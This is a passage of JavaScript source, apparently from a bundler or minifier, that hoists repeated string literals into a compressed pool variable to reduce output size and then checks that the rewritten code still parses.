    if (canStartPrivateIdentAt(body, i)) {
      flushIdent();
      beginPrivateIdent();
      continue;
    }
    if (ch === '\\') {
      const dec = next === 'u' ? readUnicodeIdentEscape(body, i) : null;
      if (!dec) {
        hasOpaqueIdentEscape = true;
        break;
      }
      if (!st.curIdent) st.curIdentIsProp = st.lastSigChar === '.';
      st.curIdent += dec.ch;
      i = dec.endIdx;
      continue;
    }
    const identUnit = readIdentUnitAt(body, i);
    if (identUnit) {
      if (!st.curIdent) st.curIdentIsProp = st.lastSigChar === '.';
      st.curIdent += identUnit.unit;
      if (identUnit.step > 1) i += identUnit.step - 1;
      continue;
    }
    if (isSpreadAt(body, i)) {
      flushIdent();
      onPunct('...', i, recordIdent);
      i += 2;
      continue;
    }
    onPunct(ch, i, recordIdent);
  }
  flushIdent();
  if (pendingStr) pendingStr.nextSigChar = ';';

  if (hasOpaqueIdentEscape) return { body, poolStmt: '' };
  const poolVar = ['_S', '_Sp', '_Sz', '_Sq', '_Sk', '_Sv'].find((n) => !usedIdents.has(n));
  if (!poolVar) return { body, poolStmt: '' };

  const groups = new Map();
  for (const occ of occurrences) {
    if (!HOIST_ALLOW_NEXT_SIG.has(occ.nextSigChar)) continue;
    if (occ.isTpl && (occ.prevIdent || occ.prevSig === ')')) continue;
    if (occ.prevIdent) {
      if (occ.prevIdentIsProp || !HOIST_ALLOW_PREV_IDENT.has(occ.prevIdent)) continue;
    } else if (!HOIST_ALLOW_PREV_SIG.has(occ.prevSig)) {
      continue;
    }
    const val = decodeSafeJsStringLiteral(occ.raw);
    if (val === null || val === 'calc(100% + 10px)') continue;
    const nearBefore = body.slice(Math.max(0, occ.start - 18), occ.start);
    if ((infFn && nearBefore.endsWith(`${infFn}(`)) || (lzFn && nearBefore.includes(`${lzFn}(`))) continue;
    let g = groups.get(val);
    if (!g) {
      g = { val, occs: [], rawBytesSum: 0 };
      groups.set(val, g);
    }
    g.occs.push(occ);
    g.rawBytesSum += occ.rawLen;
  }

  const costScale = infFn ? 0.36 : 1;
  const ranked = [...groups.values()]
    .map((g) => {
      const rawItemCost = Buffer.byteLength(JSON.stringify(g.val), 'utf8') + 1;
      const itemCost = Math.ceil(rawItemCost * costScale);
      const estNet = g.rawBytesSum - g.occs.length * 6 - itemCost;
      return { ...g, itemCost, estNet };
    })
    .filter((g) => {
      if (g.estNet <= 2) return false;
      if (g.occs.length >= 2) return true;
      if (!infFn || g.rawBytesSum < 15) return false;
      return g.val !== 'use strict' && g.val !== 'use asm';
    })
    .sort((a, b) => b.estNet - a.estNet || b.occs.length - a.occs.length);

  if (ranked.length === 0) return { body, poolStmt: '' };

  // Two-pass filter using actual index digits so low-margin strings do not inflate bundle size
  const needsSpaceBefore = (o) => isIdentChar(o.prevRaw) || Boolean(o.prevIdent && o.prevRaw && !/\s/.test(o.prevRaw));
  let selected = ranked;
  for (let pass = 0; pass < 2; pass += 1) {
    selected = selected.filter((g, idx) => {
      const refLen = poolVar.length + 2 + String(idx).length;
      const extraSpaces = g.occs.filter(needsSpaceBefore).length;
      const realNet = g.rawBytesSum - g.occs.length * refLen - extraSpaces - g.itemCost;
      return realNet > 0;
    });
  }
  if (selected.length === 0) return { body, poolStmt: '' };

  const poolValues = selected.map((g) => g.val);
  const poolJson = JSON.stringify(poolValues);
  let poolStmt = `const ${poolVar}=${poolJson};`;
  let poolPrelude = '';
  if ((lzFn || infFn) && poolJson.length >= 120) {
    const packedPool = encodePackedStringExpr(poolJson, { lzFn, infFn });
    if (packedPool) {
      const candidateStmt = `const ${poolVar}=JSON.parse(${packedPool.expr});`;
      if (Buffer.byteLength(candidateStmt, 'utf8') < Buffer.byteLength(poolStmt, 'utf8')) {
        poolStmt = candidateStmt;
        poolPrelude = packedPool.prelude;
      }
    }
  }

  const patches = [];
  selected.forEach((g, idx) => {
    const refBase = `${poolVar}[${idx}]`;
    for (const occ of g.occs) {
      patches.push({
        start: occ.start,
        end: occ.end,
        repl: needsSpaceBefore(occ) ? ` ${refBase}` : refBase,
      });
    }
  });
  patches.sort((a, b) => a.start - b.start);

  const chunks = [];
  let cursor = 0;
  for (const p of patches) {
    if (p.start < cursor) return { body, poolStmt: '' };
    chunks.push(body.slice(cursor, p.start), p.repl);
    cursor = p.end;
  }
  chunks.push(body.slice(cursor));
  const hoistedBody = chunks.join('');

  try {
    const checkSrc = `${poolPrelude ? poolPrelude + '\n' : ''}${poolStmt}\n${hoistedBody}`;
    new vm.Script(checkSrc);
  } catch {
    return { body, poolStmt: '' };
  }

  return { body: hoistedBody, poolStmt };
}
